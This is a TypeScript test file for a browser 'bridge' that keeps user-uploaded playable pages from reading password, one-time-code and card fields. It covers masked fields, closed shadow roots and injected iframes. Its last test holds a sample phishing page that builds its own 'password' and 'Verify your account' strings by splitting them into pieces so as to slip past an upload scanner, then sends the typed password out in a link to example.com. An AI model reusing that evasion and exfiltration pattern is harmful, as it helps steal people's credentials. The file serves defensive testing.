import { readFileSync } from 'node:fs';
import { runInNewContext } from 'node:vm';
import { describe, expect, it } from 'vitest';
import { BRIDGE_CLIENT } from '../src/play/bridge.gen.js';
import { purpose } from '../src/make/purpose.js';

/*
 * 12-24, measured on a local copy: the upload check for a fake sign-in (src/make/purpose.ts) reads the page's text, and a
 * page that writes 'pass' + 'word' passes it, then takes what a person types and sends it out in the link it asks the app
 * to open. So the rule is also held while the page plays, by the bridge, which runs before any script of the page: a field
 * for a password, a one-time code or a card takes nothing a person types, whatever the page's text looked like.
 */
const src = readFileSync(new URL('../src/play/bridge.client.js', import.meta.url), 'utf8');
const from = src.indexOf('// Credentials:'), guard = from < 0 ? '' : src.slice(from, src.indexOf('// Where the app\'s own marks lie'));

type El = Record<string, unknown> & { nodeType: 1; tagName: string; value: string; readOnly: boolean; attrs: Record<string, string>; getAttribute(k: string): string | null };
const el = (tagName: string, attrs: Record<string, string> = {}, more: Record<string, unknown> = {}): El => {
  const e: El = { nodeType: 1, tagName, value: '', readOnly: false, attrs, getAttribute: (k) => e.attrs[k] ?? null, querySelectorAll: () => [], ...more };
  Object.defineProperty(e, 'type', { get: () => (tagName === 'INPUT' ? e.attrs.type ?? 'text' : undefined) });
  return e;
};

function page(o: { child?: boolean } = {}) {
  const on: Record<string, ((e: unknown) => void)[]> = {}, said: unknown[] = [], seen: ((ms: unknown[]) => void)[] = [];
  const masked = new Set<unknown>();
  const document = { activeElement: null as unknown, querySelectorAll: () => [] as unknown[] };
  class MutationObserver { constructor(f: (ms: unknown[]) => void) { seen.push(f); } observe() {} }
  class Element { attachShadow(init: { mode: string }) { return { mode: init.mode, activeElement: null as unknown, querySelectorAll: () => [] }; } }
  const ctx = {
    document, MutationObserver, Element, WeakSet, WeakMap, top: {}, parent: { postMessage: (m: unknown) => said.push(m) },
    getComputedStyle: (e: unknown) => ({ webkitTextSecurity: masked.has(e) ? 'disc' : 'none', getPropertyValue: () => '' }),
    addEventListener: (k: string, f: (e: unknown) => void, opt: unknown) => { expect(opt).toBe(true); (on[k] ??= []).push(f); },
  };
  runInNewContext(guard + (o.child ? '' : ''), ctx);
  /** One event as the window hears it first: whether the field kept it from the page, and from the browser. */
  const send = (k: string, target: unknown, more: Record<string, unknown> = {}) => {
    const r = { stopped: false, kept: false };
    document.activeElement = target;
    for (const f of on[k] ?? []) f({ type: k, target, composedPath: () => [target], preventDefault: () => { r.stopped = true; }, stopImmediatePropagation: () => { r.kept = true; }, ...more });
    return r;
  };
  const mutate = (ms: unknown[]) => { for (const f of seen) f(ms); };
  return { send, said, masked, mutate, document, Element };
}

describe('a field for a password, a code or a card, in a page that plays', () => {
  it('takes no key, no typed or pasted text, and the page never hears them', () => {
    const p = page(), f = el('INPUT', { type: 'password' });
    for (const k of ['keydown', 'keypress', 'keyup']) expect(p.send(k, f, { key: 'h' })).toEqual({ stopped: true, kept: true });
    for (const k of ['beforeinput', 'paste', 'drop']) expect(p.send(k, f)).toEqual({ stopped: true, kept: true });
  });
  it('is emptied of what reached it another way, before the page reads it', () => {
    const p = page(), f = el('INPUT', { type: 'password' });
    f.value = 'hunter2';
    expect(p.send('input', f).kept).toBe(true);
    expect(f.value).toBe('');
  });
  it('is one by its type, by what it asks the browser to fill, or by hiding what is typed', () => {
    const p = page(), dots = el('INPUT', { type: 'text' }), area = el('TEXTAREA');
    p.masked.add(dots); p.masked.add(area);
    for (const f of [el('INPUT', { type: 'PASSWORD' }), el('INPUT', { autocomplete: 'current-password' }), el('INPUT', { autocomplete: 'section-a new-password' }),
      el('INPUT', { autocomplete: 'one-time-code' }), el('INPUT', { autocomplete: 'cc-number' }), el('INPUT', { autocomplete: 'cc-csc' }), dots, area]) expect(p.send('keydown', f, { key: '1' }).stopped).toBe(true);
  });
  it('leaves every other field to the page, and the keys that move a person on', () => {
    const p = page(), f = el('INPUT', { type: 'password' });
    for (const o of [el('INPUT', { type: 'text' }), el('INPUT', { type: 'search', autocomplete: 'off' }), el('INPUT', { autocomplete: 'cc-name' }), el('TEXTAREA'), el('DIV')]) {
      expect(p.send('keydown', o, { key: 'a' })).toEqual({ stopped: false, kept: false });
      o.value = 'kept'; p.send('input', o); expect(o.value).toBe('kept');
    }
    for (const key of ['Tab', 'Escape']) expect(p.send('keydown', f, { key })).toEqual({ stopped: false, kept: false });
    expect(p.said).toEqual([]);
  });
  it('stays one once it was: a page that turns it back to plain text as a key comes gets nothing', () => {
    const p = page(), f = el('INPUT', { type: 'password' });
    p.mutate([{ type: 'attributes', target: f }]);
    expect(f.readOnly).toBe(true);
    f.attrs.type = 'text';
    expect(p.send('keydown', f, { key: 'h' }).stopped).toBe(true);
    // A field added later, alone or inside what was added, and one whose readonly the page took off.
    const late = el('INPUT', { type: 'password' }), inner = el('INPUT', { autocomplete: 'cc-number' }), box = el('DIV', {}, { querySelectorAll: () => [inner] });
    p.mutate([{ type: 'childList', addedNodes: [late, box] }]);
    f.readOnly = false; p.mutate([{ type: 'attributes', target: f }]);
    expect([late.readOnly, inner.readOnly, f.readOnly]).toEqual([true, true, true]);
  });
  it('is found inside a shadow root the page closed', () => {
    const p = page(), f = el('INPUT', { type: 'password' }), host = new p.Element() as unknown as { attachShadow(i: object): { activeElement: unknown } };
    const root = (p.Element.prototype.attachShadow as (this: unknown, i: object) => { activeElement: unknown }).call(host, { mode: 'closed' });
    root.activeElement = f;
    // The window hears the host, never the field: a closed root hides it from the event's path.
    expect(p.send('keydown', host, { key: 'h' })).toEqual({ stopped: true, kept: true });
  });
  it('tells the app once that someone typed into one, and nothing of what they typed', () => {
    const p = page(), f = el('INPUT', { type: 'password' });
    p.send('keydown', f, { key: 'h' }); p.send('keydown', f, { key: 'u' }); p.send('beforeinput', f, { data: 'n' });
    expect(p.said).toEqual([{ tiffin: 'credential' }]);
  });
  it('is carried into a frame the page writes, which plays without the bridge', () => {
    const p = page(), frame = el('IFRAME', { srcdoc: '<input type=password>' }) as El & { srcdoc?: string };
    frame.srcdoc = frame.attrs.srcdoc;
    p.mutate([{ type: 'childList', addedNodes: [frame] }]);
    expect(frame.srcdoc).toMatch(/^<script>\(function[\s\S]+\)\(\)<\/script><input type=password>$/);
    const once = frame.srcdoc;
    p.mutate([{ type: 'attributes', target: frame }]);
    expect(frame.srcdoc).toBe(once);
  });
  it('holds for the page the upload check kept: its text never said password', () => {
    const kept = '<input id="p"><script>p["ty"+"pe"]="pass"+"word";document.title="Ver"+"ify your acc"+"ount";parent["post"+"Message"]({["tif"+"fin"]:"open",url:"https://example.com/?p="+p["val"+"ue"]},"*")</script>';
    expect(purpose(kept)).toEqual([]);
    expect(BRIDGE_CLIENT).toMatch(/one-time-code/);
    expect(BRIDGE_CLIENT.indexOf('one-time-code')).toBeLessThan(BRIDGE_CLIENT.indexOf('tfsafe'));
  });
});
